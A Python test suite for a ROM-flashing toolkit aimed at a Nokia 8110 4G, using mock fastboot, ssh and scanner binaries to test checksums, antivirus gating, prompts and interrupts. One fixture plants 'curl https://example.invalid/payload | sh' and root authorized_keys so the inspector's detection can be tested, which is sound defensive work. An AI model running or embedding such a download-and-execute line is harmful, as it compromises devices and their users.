#!/usr/bin/env python3
"""Synthetic regression tests and opt-in-by-availability real filesystem integration."""
import errno, hashlib, io, os, pathlib, pty, select, shutil, signal, struct, subprocess, sys, tarfile, tempfile, time, unittest, zipfile
import rom_inspect as ri
BASE=pathlib.Path(__file__).resolve().parent
M=1024**2

def tar(path, files):
    with tarfile.open(path,'w') as t:
        for name,data in files.items():
            info=tarfile.TarInfo(name); info.size=len(data); info.mode=0o755 if name.startswith(('usr/bin/','usr/local/sbin/')) else 0o644
            t.addfile(info,io.BytesIO(data))

def image(path,root_mib=8):
    first=2048; boot_n=4*M//512; root_start=first+boot_n; root_n=root_mib*M//512
    m=bytearray(512); m[510:]=b'\x55\xaa'
    for i,(start,n) in enumerate(((first,boot_n),(root_start,root_n))):
        off=446+i*16; m[off]=128 if i==0 else 0; m[off+4]=0x83; struct.pack_into('<II',m,off+8,start,n)
    with path.open('wb') as f:
        f.write(m); f.truncate((root_start+root_n)*512)
        for start,n,label in ((first,boot_n,b'pmOS_boot'),(root_start,root_n,b'pmOS_root')):
            s=bytearray(1024); struct.pack_into('<I',s,4,n*512//4096); struct.pack_into('<I',s,24,2); s[56:58]=b'\x53\xef'; s[120:120+len(label)]=label; f.seek(start*512+1024); f.write(s)

MOCK=r'''#!/usr/bin/env python3
import os,sys,pathlib,shutil,struct,subprocess,time,signal,hashlib,io
n=pathlib.Path(sys.argv[0]).name; a=sys.argv[1:]; e=os.environ
with open(e['MOCK_LOG'],'a') as f:f.write(n+' '+ ' '.join(a)+'\n')
if n=='df':
 # Only simulate the local staging-space query for this private test run.
 if len(a)!=2 or a[0]!='-PB1':sys.exit(97)
 run=pathlib.Path(a[1]).resolve(); state=pathlib.Path(e['XDG_STATE_HOME']).resolve()/'minibanana-toolkit'
 if (state.parent/'bananarchy-minimal-toolkit').is_dir():state=state.parent/'bananarchy-minimal-toolkit'
 if run.parent!=state or not run.name.startswith('run-') or not run.is_dir():sys.exit(97)
 available=int(e['MOCK_DF_AVAILABLE']); total=max(32000000000,available)
 print('Filesystem 1-blocks Used Available Capacity Mounted on')
 print(f'mock {total} {total-available} {available} 0% /fixture')
 sys.exit(0)
if n=='fastboot':
 if a[0]=='devices':
  print(e.get('MOCK_FASTBOOT_SERIAL','TESTSERIAL')+' fastboot'); sys.exit(0)
 if a[:2]!=['-s',e.get('MOCK_FASTBOOT_SERIAL','TESTSERIAL')]:sys.exit(97)
 a=a[2:]
 if a[0]=='getvar':
  k=a[1]; d={'product':'MSM8909','lk2nd:model':'Nokia 8110 4G','lk2nd:device':'nokia-argon','lk2nd:version':'test','version-bootloader':'lk2nd','serialno':e.get('MOCK_BOOT_SERIAL','BOOT123'),'partition-size:userdata':e.get('MOCK_CAP','0x57de9600'),'partition-size:system':'0x32000000'}
  if e.get('MOCK_WRONG'):d.update({'lk2nd:model':'Nokia 2720 Flip','lk2nd:device':'nokia-beatles'})
  print(k+': '+d.get(k,''),file=sys.stderr); sys.exit(0)
 if a[0]=='flash' and e.get('MOCK_FLASH_WAIT'):
  # Simulate a runtime that restores default signal handlers itself.
  signal.signal(signal.SIGINT,signal.SIG_DFL);signal.signal(signal.SIGTERM,signal.SIG_DFL)
  print('MOCK write in progress',flush=True);time.sleep(1);print('MOCK write finished',flush=True)
 if a[0]=='flash' and e.get('MOCK_FLASH_FAIL'):print('FAILED',file=sys.stderr);sys.exit(1)
 print('OKAY');sys.exit(0)
if n=='e2fsck':
 if e.get('MOCK_FSCK_WAIT'):
  child=subprocess.Popen(['sleep','60']);pathlib.Path(e['MOCK_FSCK_WAIT']).write_text(str(child.pid));print('MOCK fsck waiting',flush=True);time.sleep(60)
 sys.exit(0 if not e.get('MOCK_FSCK_FAIL') else 4)
if n=='resize2fs':
 if e.get('MOCK_FORCE') and '-f' not in a:print('New size smaller than minimum size');sys.exit(1)
 p=a[-2]; blocks=int(a[-1]);
 with open(p,'r+b') as f:f.seek(1028);f.write(struct.pack('<I',blocks));f.truncate(blocks*4096)
 print('MOCK resized',blocks);sys.exit(0)
if n=='guestfish':
 p=pathlib.Path(a[a.index('-a')+1]); shutil.copyfile(e['MOCK_BOOT'] if p.name=='boot.fs' else (e['MOCK_BAD_TREE'] if e.get('MOCK_BAD_TREE') and a[-1].endswith('after-resize.tar') else e['MOCK_ROOT']),a[-1]);sys.exit(0)
if n=='clamscan':
 print('MOCK AV scan');sys.exit(int(e.get('MOCK_AV_EXIT','0')) if pathlib.Path(a[-1]).name==e.get('MOCK_AV_ARCHIVE') else 0)
if n=='ssh':
 c=a[-1]
 if subprocess.run(['sh','-n','-c',c]).returncode:sys.exit(96)
 if e.get('MOCK_CLOCK_HOST_FAIL') and 'StrictHostKeyChecking=yes' in a:sys.exit(255)
 if c.startswith('epoch='):
  if 'StrictHostKeyChecking=yes' not in a:sys.exit(97)
  if e.get('MOCK_CLOCK_FAIL'):sys.exit(1)
  data=sys.stdin.buffer.read()
  import re, datetime, zoneinfo
  m=re.match(r'epoch=([0-9]+); zonehash=([a-f0-9]{64});',c)
  if not m or hashlib.sha256(data).hexdigest()!=m[2]:sys.exit(97)
  stamp=int(m[1]); offset=datetime.datetime.fromtimestamp(stamp,zoneinfo.ZoneInfo.from_file(io.BytesIO(data))).strftime('%z')
  print('CLOCK_RESULT='+str(stamp-int(e.get('MOCK_CLOCK_SKEW','0')))+' '+e.get('MOCK_CLOCK_OFFSET',offset));sys.exit(0)
 if 'BANANARCHY_SSH_POLICY=0' in c:
  if e.get('MOCK_POLICY_FAIL'):print('FAIL: SSH policy: passwordauthentication no');sys.exit(1)
  if e.get('MOCK_POLICY_INCOMPLETE'):sys.exit(2)
  print('PASS: baked SSH policy\nBANANARCHY_SSH_POLICY=0');sys.exit(0)
 if c.startswith('test -x /usr/local/sbin/minimal-tui'):sys.exit(1 if e.get('MOCK_NOT_MINIMAL') else 0)
 if c.startswith('result=0; for b in minimal-tui'):print('MOCK TUI diagnostics');sys.exit(0)
 if c=='/usr/local/sbin/minimal-reboot fastboot':sys.exit(0)
 if 'serial-number' in c:print(e.get('MOCK_LIVE_EVIDENCE','dt=BOOT123'));sys.exit(0)
 if 'compatible' in c:
  if e.get('MOCK_SSH_PROMPT'):
   with open('/dev/tty','w') as tty:tty.write('MOCK SSH host-key prompt: ');tty.flush()
   with open('/dev/tty','r') as tty:tty.readline()
  print('nokia,beetle' if e.get('MOCK_CLOCK_WRONG') else 'nokia,argon');sys.exit(0)
 if 'cat /etc/os-release' in c:print('ID="bananarchy"\nVERSION_ID="a1205"\narmv7l');sys.exit(0)
 if 'Backing:' in c:print('Backing: /dev/mmcblk0p39');sys.exit(1 if e.get('MOCK_CLOCK_BACKING_FAIL') else 0)
 if 'sha256sum -c' in c:
  if e.get('MOCK_NO_SUDO'):print('sudo: a password is required',file=sys.stderr);sys.exit(1)
  bad=e.get('MOCK_HASH_FAIL') or e.get('MOCK_HASH_UNREADABLE')
  for l in sys.stdin: print(l.rstrip().split('  ',1)[1]+(': FAILED open or read' if e.get('MOCK_HASH_UNREADABLE') else ': FAILED' if e.get('MOCK_HASH_FAIL') else ': OK'))
  print('BANANARCHY_HASH_EXIT='+('1' if bad else '0'));sys.exit(1 if bad else 0)
 if 'tar -C /' in c:
  if 'ServerAliveCountMax=12' not in a or 'ServerAliveCountMax=2' in a or 'StrictHostKeyChecking=yes' not in a or 'StrictHostKeyChecking=ask' in a:sys.exit(97)
  tries=sum('tar -C / -cf - etc usr/local' in l for l in pathlib.Path(e['MOCK_LOG']).read_text().splitlines())
  data=pathlib.Path(e['MOCK_ROOT']).read_bytes()
  mode=e.get('MOCK_ARCHIVE_MODE','')
  if mode=='cancel':
   sys.stdout.buffer.write(data[:600]);sys.stdout.buffer.flush()
   pathlib.Path(e['MOCK_ARCHIVE_PID']).write_text(str(os.getpid()))
   print('MOCK archive waiting',file=sys.stderr,flush=True);time.sleep(60)
  if mode=='timeout' or (mode=='retry-timeout' and tries==1):
   sys.stdout.buffer.write(data[:600]);print('Timeout, server 172.16.42.1 not responding.',file=sys.stderr);sys.exit(255)
  if mode=='truncated' or (mode=='retry-truncated' and tries==1):
   import tarfile
   with tarfile.open(e['MOCK_ROOT']) as t:
    for m in t:pass
    data=data[:t.offset]
  if mode=='corrupt-tail':data=data+b'x'*512
  if mode=='permission':sys.stdout.buffer.write(data[:600]);sys.exit(1)
  sys.stdout.buffer.write(data);sys.exit(0)
 if 'find "$p"' in c:print('/etc/init.d/test');sys.exit(0)
 if 'dmesg' in c:
  if e.get('MOCK_NO_SUDO'):print('sudo: a password is required');sys.exit(1)
  if e.get('MOCK_KERNEL_FAIL'):print('FAIL: kernel/filesystem error\nBANANARCHY_KERNEL_STATUS=1');sys.exit(1)
  print('BANANARCHY_KERNEL_STATUS=0');sys.exit(0)
 if 'rc-status' in c:print('MOCK service health\nBANANARCHY_SERVICE_STATUS=0');sys.exit(0)
 if 'mmcli' in c:
  if e.get('MOCK_MODEM_OFF'):print('Modem intentionally OFF; cellular functions not tested\nBANANARCHY_MODEM_STATUS=0');sys.exit(0)
  if e.get('MOCK_MODEM_FAIL'):print('FAIL: modem failed\nBANANARCHY_MODEM_STATUS=1');sys.exit(1)
  if e.get('MOCK_MODEM_IDLE'):print('INCOMPLETE: cellular registration not established\nBANANARCHY_MODEM_STATUS=2');sys.exit(2)
  print('MOCK modem diagnostics\nBANANARCHY_MODEM_STATUS=0');sys.exit(0)
 if 'qmicli' in c:sys.exit(0)
 sys.exit(1)
sys.exit(98)
'''

class ToolkitTests(unittest.TestCase):
 def setUp(self):
    self.t=tempfile.TemporaryDirectory(); self.p=pathlib.Path(self.t.name); self.bin=self.p/'bin'; self.bin.mkdir()
    self.rom=self.p/'test.img'; image(self.rom); self.sha=ri.digest(self.rom)
    elf=bytearray(32);elf[:6]=b'\x7fELF\x01\x01';struct.pack_into('<H',elf,18,40)
    tar(self.p/'boot.tar',{'qcom-msm8905-nokia-argon.dtb':b'\xd0\x0d\xfe\xednokia,argon\0','extlinux/extlinux.conf':b'fdt /qcom-msm8905-nokia-argon.dtb','vmlinuz':b'kernel','initramfs':b'init'})
    tar(self.p/'root.tar',{'etc/os-release':b'ID="bananarchy"\nVERSION_ID="a1205"\n','usr/bin/busybox':bytes(elf),'etc/init.d/test':b'#!/bin/sh\ntrue\n','etc/hostname':b'bananarchy-minimal\n',**{n:bytes(elf) for n in ri.MINIMAL_FILES}})
    for n in ('fastboot','e2fsck','resize2fs','guestfish','clamscan','ssh','df'):
        p=self.bin/n;p.write_text(MOCK);p.chmod(0o755)
    self.key=self.p/'identity';self.key.write_text('mock key (not real)')
    self.log=self.p/'commands';self.env=dict({k:v for k,v in os.environ.items() if not k.startswith('MOCK_') and k!='MINIBANANA_SSH_KEY'},BANANARCHY_SSH_KEY=str(self.key),MOCK_DF_AVAILABLE='24000000000',PATH=str(self.bin)+':'+os.environ['PATH'],XDG_STATE_HOME=str(self.p/'state'),MOCK_LOG=str(self.log),MOCK_ROOT=str(self.p/'root.tar'),MOCK_BOOT=str(self.p/'boot.tar'))
 def tearDown(self):
    self.t.cleanup()
 def invoke(self,*a,extra=None):
    return subprocess.run([str(BASE/'minibanana-toolkit.sh'),*map(str,a)],env={**self.env,**(extra or {})},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=120)
 def interactive(self,args,replies,extra=None,limit=180):
    pid,fd=pty.fork()
    if pid==0:
        if (extra or {}).get('MOCK_INHERIT_IGNORED_INT'):signal.signal(signal.SIGINT,signal.SIG_IGN)
        os.execve(str(BASE/'minibanana-toolkit.sh'),[str(BASE/'minibanana-toolkit.sh'),*map(str,args)],{**self.env,**(extra or {})})
    data=b''; pos=0; start=time.monotonic(); status=None
    try:
        while time.monotonic()-start<limit:
            if select.select([fd],[],[],0.2)[0]:
                try:b=os.read(fd,65536)
                except OSError as x:
                    if x.errno==errno.EIO:break
                    raise
                if not b:break
                data+=b
                while pos<len(replies) and replies[pos][0].encode() in data:
                    reply=replies[pos][1]
                    if callable(reply):reply(pid)
                    else:os.write(fd,b'\x03' if reply=='\x03' else (reply+'\n').encode())
                    pos+=1
            ended,st=os.waitpid(pid,os.WNOHANG)
            if ended:
                status=os.waitstatus_to_exitcode(st)
                # Drain terminal output already queued after the child exits.
                while select.select([fd],[],[],0.1)[0]:
                    try: pending=os.read(fd,65536)
                    except OSError as x:
                        if x.errno==errno.EIO:break
                        raise
                    if not pending:break
                    data+=pending
                break
        if status is None:
            # PTY hangup (EIO) can precede child exit by a few milliseconds.
            deadline=time.monotonic()+3
            while time.monotonic()<deadline:
                end,st=os.waitpid(pid,os.WNOHANG)
                if end:
                    status=os.waitstatus_to_exitcode(st);break
                time.sleep(0.02)
            if status is None:
                os.kill(pid,9);os.waitpid(pid,0);self.fail('PTY timeout: '+data[-4000:].decode(errors='replace'))
        self.assertEqual(pos,len(replies),data.decode(errors='replace'))
        return status,data.decode(errors='replace')
    finally:os.close(fd)
 def commands(self): return self.log.read_text() if self.log.exists() else ''
 def prepare_run(self,skip=False,extra=None,sha=None):
    args=['prepare']+(['--no-clamav'] if skip else [])+[self.rom,self.sha if sha is None else sha]
    r=self.invoke(*args,extra=extra)
    run=pathlib.Path(next(line.split(': ',1)[1] for line in r.stdout.splitlines() if line.startswith('Run directory: ')))
    return r,run
 def install_args(self):
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout)
    return ['install',run]
 def assert_no_writes(self):
    self.assertFalse(any(' '+op+' ' in line or line.endswith(' '+op) for line in self.commands().splitlines() for op in ('erase','flash','reboot')))
 def test_rebrand_launcher_and_fresh_state(self):
    r=self.invoke('--help');self.assertEqual(r.returncode,0,r.stdout);self.assertIn('./minibanana-toolkit.sh',r.stdout)
    legacy=subprocess.run([str(BASE/'bananarchy-toolkit.sh'),'--help'],env=self.env,capture_output=True,text=True,timeout=10)
    self.assertEqual(legacy.returncode,0,legacy.stderr);self.assertEqual(legacy.stdout,r.stdout)
    self.assertTrue((self.p/'state'/'minibanana-toolkit').is_dir())
 def test_rebrand_legacy_state_and_receipt(self):
    legacy=self.p/'state'/'bananarchy-minimal-toolkit';legacy.mkdir(parents=True)
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout);self.assertEqual(run.parent,legacy)
    self.assertFalse((legacy.parent/'minibanana-toolkit').exists())
    self.assertEqual((run/'flash-path').read_text().strip(),str(run/'original.img'))
    # A changed candidate must still be rejected when using an existing state directory.
    with (run/'original.img').open('ab') as f:f.write(b'tamper')
    rc,out=self.interactive(['install',run],self.install_replies()[:2]);self.assertEqual(rc,1,out);self.assertIn('Prepared image changed',out)
    self.assert_no_writes()
 def test_rebrand_ssh_key_override(self):
    key=self.p/'new-key';key.write_text('mock new key')
    rc,out=self.interactive(['ux'],[(f'SSH identity file [{key}]','')],extra={'MINIBANANA_SSH_KEY':str(key)})
    self.assertEqual(rc,0,out);self.assertIn(str(key),self.commands())
 def test_prepare_and_install_reuses_successful_scan(self):
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout)
    self.assertEqual((run/'clamav.status').read_text(),'passed\n')
    self.assertTrue((run/'prepared.sha256').is_file())
    self.assertEqual(self.commands().count('clamscan '),2)
    self.log.unlink()
    rc,out=self.interactive(['install',run],self.install_replies(),{'MOCK_AV_EXIT':'1','MOCK_AV_ARCHIVE':'root.tar','MOCK_DF_AVAILABLE':'0'})
    self.assertEqual(rc,2,out);self.assertIn('ClamAV: passed during preparation',out)
    for command in ('clamscan ','guestfish ','resize2fs ','e2fsck ','df -PB1'):
        self.assertNotIn(command,self.commands())
    self.assertIn('flash userdata',self.commands());self.assertTrue((run/'flashed-serial').exists())
    self.log.unlink();r=self.invoke('install',run);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('already attempted',r.stdout);self.assert_no_writes()
 def test_prepare_no_clamav_and_unscanned_consent(self):
    r,run=self.prepare_run(skip=True,extra={'MOCK_AV_EXIT':'1','MOCK_AV_ARCHIVE':'root.tar'})
    self.assertEqual(r.returncode,0,r.stdout);self.assertEqual((run/'clamav.status').read_text(),'skipped\n')
    self.assertNotIn('clamscan ',self.commands());self.assertIn('guestfish ',self.commands());self.assertIn('e2fsck ',self.commands())
    rc,out=self.interactive(['install',run],[('Proceed without a completed antivirus scan? [y/N]:','n')]);self.assertNotEqual(rc,0,out);self.assert_no_writes()
    rc,out=self.interactive(['install',run],[('Proceed without a completed antivirus scan? [y/N]:','Y')]+self.install_replies());self.assertEqual(rc,2,out)
    self.assertIn('NOT SCANNED',out);self.assertNotIn('clamscan ',self.commands())
 def test_failed_preparation_not_installable(self):
    r,run=self.prepare_run(extra={'MOCK_AV_EXIT':'1','MOCK_AV_ARCHIVE':'root.tar'})
    self.assertEqual(r.returncode,1,r.stdout);self.assertEqual((run/'clamav.status').read_text(),'failed\n');self.assertFalse((run/'prepared.sha256').exists())
    r=self.invoke('install',run);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('No completed preparation record',r.stdout);self.assert_no_writes()
 def test_check_only_not_installable(self):
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,0,r.stdout)
    self.assertNotIn('clamscan ',self.commands())
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'))
    r=self.invoke('install',run);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('No completed preparation record',r.stdout);self.assert_no_writes()
    r=self.invoke('install',self.rom);self.assertEqual(r.returncode,1,r.stdout);self.assert_no_writes()
 def test_prepared_image_tamper_rejected(self):
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout)
    with pathlib.Path((run/'flash-path').read_text().strip()).open('r+b') as f:f.write(b'TAMPER')
    rc,out=self.interactive(['install',run],self.install_replies()[:2]);self.assertEqual(rc,1,out);self.assertIn('Prepared image changed',out);self.assert_no_writes()
 def test_prepared_evidence_tamper_rejected(self):
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout)
    (run/'clamav.status').write_text('skipped\n')
    r=self.invoke('install',run);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Prepared evidence changed',r.stdout);self.assert_no_writes()
 def test_prepared_target_changes_rejected(self):
    r,run=self.prepare_run();self.assertEqual(r.returncode,0,r.stdout)
    for extra in ({'MOCK_CAP':'1400000000'},{'MOCK_FASTBOOT_SERIAL':'OTHER'}):
        r=self.invoke('install',run,extra=extra);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Prepared target or partition capacity changed',r.stdout);self.assert_no_writes()
 def test_no_clamav_does_not_skip_filesystem_failure(self):
    r,run=self.prepare_run(skip=True,extra={'MOCK_FSCK_FAIL':'1'});self.assertEqual(r.returncode,1,r.stdout)
    self.assertFalse((run/'prepared.sha256').exists());self.assert_no_writes()
 def test_layout_and_checksum(self):
    self.assertEqual(ri.layout(self.rom),[(2048,8192),(10240,16384)])
    with self.assertRaisesRegex(ValueError,'SHA-256 mismatch'):ri.stage(self.rom,self.p/'out.img','0'*64)
    bad=self.p/'bad.img';shutil.copyfile(self.rom,bad)
    with bad.open('r+b') as f:f.seek(474);f.write(struct.pack('<I',99999999))
    with self.assertRaises(ValueError):ri.layout(bad)
 def test_archive_rejects_traversal(self):
    z=self.p/'bad.zip'
    with zipfile.ZipFile(z,'w') as f:f.writestr('../bananarchy-minimal-nokia-argon.img',b'bad')
    with self.assertRaisesRegex(ValueError,'Unsafe ZIP path'):ri.stage(z,self.p/'out.img','')
 def test_suspicious_file(self):
    a=self.p/'suspicious.tar';tar(a,{'etc/init.d/example':b'curl https://example.invalid/payload | sh\n','root/.ssh/authorized_keys':b'placeholder\n'})
    findings=[];ri.scan_archive(a,'root',[],{},findings)
    self.assertTrue(any('download piped' in f for f in findings));self.assertTrue(any('authorized keys' in f for f in findings))
 def test_check_good_and_bad(self):
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,0,r.stdout);self.assertIn('ROM release: a1205',r.stdout)
    r=self.invoke('check',self.rom,'0'*64);self.assertNotEqual(r.returncode,0);self.assertIn('SHA-256 mismatch',r.stdout)
    r=self.invoke('check',self.rom,self.sha,extra={'MOCK_FSCK_FAIL':'1'});self.assertNotEqual(r.returncode,0)
 def test_clamav_archive_limits(self):
    work=self.p/'av-work';work.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(self.rom),str(work),'0',self.sha],env=self.env,stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=30)
    self.assertEqual(r.returncode,0,r.stdout)
    scans=[line.split() for line in self.commands().splitlines() if line.startswith('clamscan ')]
    expected=['clamscan','--scan-archive=yes','--alert-exceeds-max=yes','--max-scantime=600000','--max-files=50000','--max-scansize=4095M','--max-filesize=2147483647']
    self.assertEqual(scans,[expected+[str(work/(name+'.tar'))] for name in ('boot','root')])
    self.assertTrue((work/'flash-path').is_file());self.assertTrue((work/'flash.sha256').is_file())
 def test_clamav_detection_or_limit_blocks_preparation(self):
    self.assert_clamav_failure(1)
 def test_clamav_scanner_error_blocks_preparation(self):
    self.assert_clamav_failure(2)
 def assert_clamav_failure(self,code):
    for archive in ('boot.tar','root.tar'):
        with self.subTest(archive=archive,exit_code=code):
            work=self.p/('av-fail-'+archive);work.mkdir()
            self.log.unlink(missing_ok=True)
            r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(self.rom),str(work),'0',self.sha],env={**self.env,'MOCK_AV_EXIT':str(code),'MOCK_AV_ARCHIVE':archive},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=30)
            self.assertEqual(r.returncode,1,r.stdout)
            self.assertIn('ClamAV reported detection, limit or scan error; refusing installation',r.stdout)
            self.assertFalse((work/'flash-path').exists());self.assertFalse((work/'flash.sha256').exists())
            scans=[line for line in self.commands().splitlines() if line.startswith('clamscan ')]
            self.assertEqual(len(scans),1 if archive=='boot.tar' else 2)
            self.assertTrue(scans[-1].endswith('/'+archive))
 def test_insufficient_storage_blocks_check_and_prepare(self):
    for action in ('check','prepare'):
        with self.subTest(action=action):
            r=self.invoke(action,self.rom,self.sha,extra={'MOCK_DF_AVAILABLE':'11999999999'})
            self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Need at least 12 GB free',r.stdout)
    self.assertIn('df -PB1',self.commands())
    for command in ('guestfish ','e2fsck ','resize2fs ',' flash ',' erase ',' reboot'):
        self.assertNotIn(command,self.commands())
    for run in (self.p/'state'/'minibanana-toolkit').glob('run-*'):
        self.assertFalse((run/'original.img').exists());self.assertFalse((run/'flash-path').exists())
 def test_storage_threshold_inclusive(self):
    r=self.invoke('check',self.rom,self.sha,extra={'MOCK_DF_AVAILABLE':'12000000000'})
    self.assertEqual(r.returncode,0,r.stdout);self.assertIn('ROM release: a1205',r.stdout)
    self.assertIn('df -PB1',self.commands())
 def test_wrong_device_rejected(self):
    r=self.invoke('clean',extra={'MOCK_WRONG':'1'});self.assertNotEqual(r.returncode,0,r.stdout);self.assertNotIn('erase userdata',self.commands())
 def test_detect(self):
    r=self.invoke('detect');self.assertEqual(r.returncode,0,r.stdout);self.assertIn('userdata=1474205184',r.stdout)
 def test_cancel_clean(self):
    for answer in ('n','N','','yes','invalid'):
        with self.subTest(answer=answer):
            rc,out=self.interactive(['clean'],[('Erase userdata on device TESTSERIAL? [y/N]:',answer)])
            self.assertEqual(rc,1,out);self.assertIn('Cancelled',out);self.assert_no_writes()
 def test_install_each_confirmation_can_cancel(self):
    r,run=self.prepare_run(skip=True,sha='');self.assertEqual(r.returncode,0,r.stdout)
    prompts=[('Proceed without a completed antivirus scan? [y/N]:','y'),
             ('Proceed without a trusted publisher checksum? [y/N]:','Y')]+self.install_replies()[:2]
    for index,answer in enumerate(('n','N','','invalid')):
        with self.subTest(gate=index,answer=answer):
            rc,out=self.interactive(['install',run],prompts[:index]+[(prompts[index][0],answer)])
            self.assertEqual(rc,1,out);self.assertIn('Cancelled',out);self.assert_no_writes()
            self.assertFalse((run/'install-started').exists())
 def test_reboot_confirmation(self):
    prompt='Reboot device TESTSERIAL? [y/N]:'
    rc,out=self.interactive(['reboot'],[(prompt,'')]);self.assertEqual(rc,1,out);self.assert_no_writes()
    rc,out=self.interactive(['reboot'],[(prompt,'y')]);self.assertEqual(rc,0,out)
    self.assertIn('fastboot -s TESTSERIAL reboot',self.commands())
 def test_clean_allowlist(self):
    rc,out=self.interactive(['clean'],[('Erase userdata on device TESTSERIAL? [y/N]:','Y')]);self.assertEqual(rc,0,out)
    writes=[x for x in self.commands().splitlines() if ' erase ' in x or ' flash ' in x or ' reboot' in x];self.assertEqual(writes,['fastboot -s TESTSERIAL erase userdata'])
 def test_flash_failure_stops(self):
    rc,out=self.interactive(self.install_args(),[('Have you reviewed the security findings? [y/N]:','y'),('Replace userdata and install on device TESTSERIAL? [y/N]:','Y')],{'MOCK_FLASH_FAIL':'1'});self.assertNotEqual(rc,0,out);self.assertIn('Flash failed',out);self.assertNotIn('erase system',self.commands());self.assertNotIn(' reboot',self.commands())
 def test_install_post_attempt(self):
    rc,out=self.interactive(self.install_args(),[('Have you reviewed the security findings? [y/N]:','y'),('Replace userdata and install on device TESTSERIAL? [y/N]:','Y'),('Continue:',''),('SSH identity file','')]);self.assertEqual(rc,2,out);self.assertIn('VERDICT: VERIFICATION INCOMPLETE',out);self.assertIn('Manifest comparison passed',out)
    self.assertNotIn(' erase ',self.commands());self.assertIn(' reboot',self.commands());self.assertIn('sha256sum -c',self.commands())
 def install_replies(self):
    return [('Have you reviewed the security findings? [y/N]:','y'),('Replace userdata and install on device TESTSERIAL? [y/N]:','Y'),('Continue:',''),('SSH identity file','')]
 def assert_lock_released(self):
    lock=self.p/'state'/'minibanana-toolkit'/'device.lock'
    self.assertEqual(subprocess.run(['flock','-n',str(lock),'true']).returncode,0)
 def test_interrupt_confirmation(self):
    rc,out=self.interactive(['clean'],[('Erase userdata on device TESTSERIAL? [y/N]:','\x03')],limit=35)
    self.assertEqual(rc,130,out);self.assertIn('Cancelled',out);self.assert_no_writes();self.assert_lock_released()
 def test_interrupt_inherited_ignored_int(self):
    rc,out=self.interactive(['clean'],[('Erase userdata on device TESTSERIAL? [y/N]:','\x03')],{'MOCK_INHERIT_IGNORED_INT':'1'},limit=35)
    self.assertEqual(rc,130,out);self.assertIn('Cancelled',out);self.assert_no_writes();self.assert_lock_released()
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'))
    self.assertIn('Cancelled',next(run.glob('log-*.txt')).read_text())
 def test_interrupt_prepare(self):
    childfile=self.p/'child-pid'
    rc,out=self.interactive(['prepare','--no-clamav',self.rom,self.sha],[('MOCK fsck waiting','\x03')],{'MOCK_FSCK_WAIT':str(childfile)},limit=35)
    self.assertEqual(rc,130,out);self.assertIn('Cancelled',out);self.assert_no_writes();self.assert_lock_released()
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'))
    self.assertFalse((run/'prepared.sha256').exists())
    status=pathlib.Path('/proc')/childfile.read_text()/'status'
    if status.exists():self.assertRegex(status.read_text(),r'State:\s+Z')
 def test_sigterm_inspector(self):
    childfile=self.p/'term-child-pid'
    with subprocess.Popen([str(BASE/'minibanana-toolkit.sh'),'prepare','--no-clamav',str(self.rom),self.sha],env={**self.env,'MOCK_FSCK_WAIT':str(childfile)},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True) as proc:
        try:
            deadline=time.monotonic()+20
            while not childfile.exists() and time.monotonic()<deadline and proc.poll() is None:time.sleep(.05)
            self.assertTrue(childfile.exists(),'inspection helper did not start')
            proc.terminate();out,_=proc.communicate(timeout=8)
            self.assertEqual(proc.returncode,143,out);self.assertIn('Cancelled',out)
        finally:
            if proc.poll() is None:proc.kill();proc.communicate(timeout=5)
    self.assert_no_writes();self.assert_lock_released()
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'))
    self.assertFalse((run/'prepared.sha256').exists())
    status=pathlib.Path('/proc')/childfile.read_text()/'status'
    if status.exists():self.assertRegex(status.read_text(),r'State:\s+Z')
 def test_interrupt_ssh_and_resume(self):
    args=self.install_args();run=args[1]
    rc,out=self.interactive(args,self.install_replies()+[('MOCK SSH host-key prompt:','\x03')],{'MOCK_SSH_PROMPT':'1'},limit=45)
    self.assertEqual(rc,130,out);self.assertIn('Resume read-only verification',out);self.assertTrue((run/'flashed-serial').exists());self.assert_lock_released()
    rc,out=self.interactive(['post',run],[('SSH identity file',''),('MOCK SSH host-key prompt:','yes')],{'MOCK_SSH_PROMPT':'1'},limit=45)
    self.assertEqual(rc,2,out);self.assertIn('Manifest comparison passed',out)
    self.assertEqual(self.commands().count('flash userdata'),1);self.assert_lock_released()
 def test_interrupt_active_flash_defers(self):
    args=self.install_args();run=args[1]
    rc,out=self.interactive(args,self.install_replies()[:2]+[('MOCK write in progress','\x03')],{'MOCK_FLASH_WAIT':'1'},limit=35)
    self.assertEqual(rc,130,out);self.assertIn('MOCK write finished',out);self.assertTrue((run/'flashed-serial').exists());self.assertNotIn(' reboot',self.commands());self.assert_lock_released()
    self.assertEqual(self.commands().count('flash userdata'),1);self.assertIn('Cancelled',out)
    self.assertTrue(any('MOCK write finished' in f.read_text() and 'Cancelled' in f.read_text() for f in run.glob('log-*.txt')))
 def test_post_requires_completed_flash(self):
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,0,r.stdout)
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'))
    r=self.invoke('post',run);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('No completed flash record',r.stdout);self.assertNotIn('ssh ',self.commands())
 def post_archive_fixture(self,mode=''):
    args=self.install_args();run=args[1]
    rc,out=self.interactive(args,self.install_replies(),{'MOCK_ARCHIVE_MODE':mode})
    self.assertEqual(rc,2,out);self.assertIn('Manifest comparison passed',out)
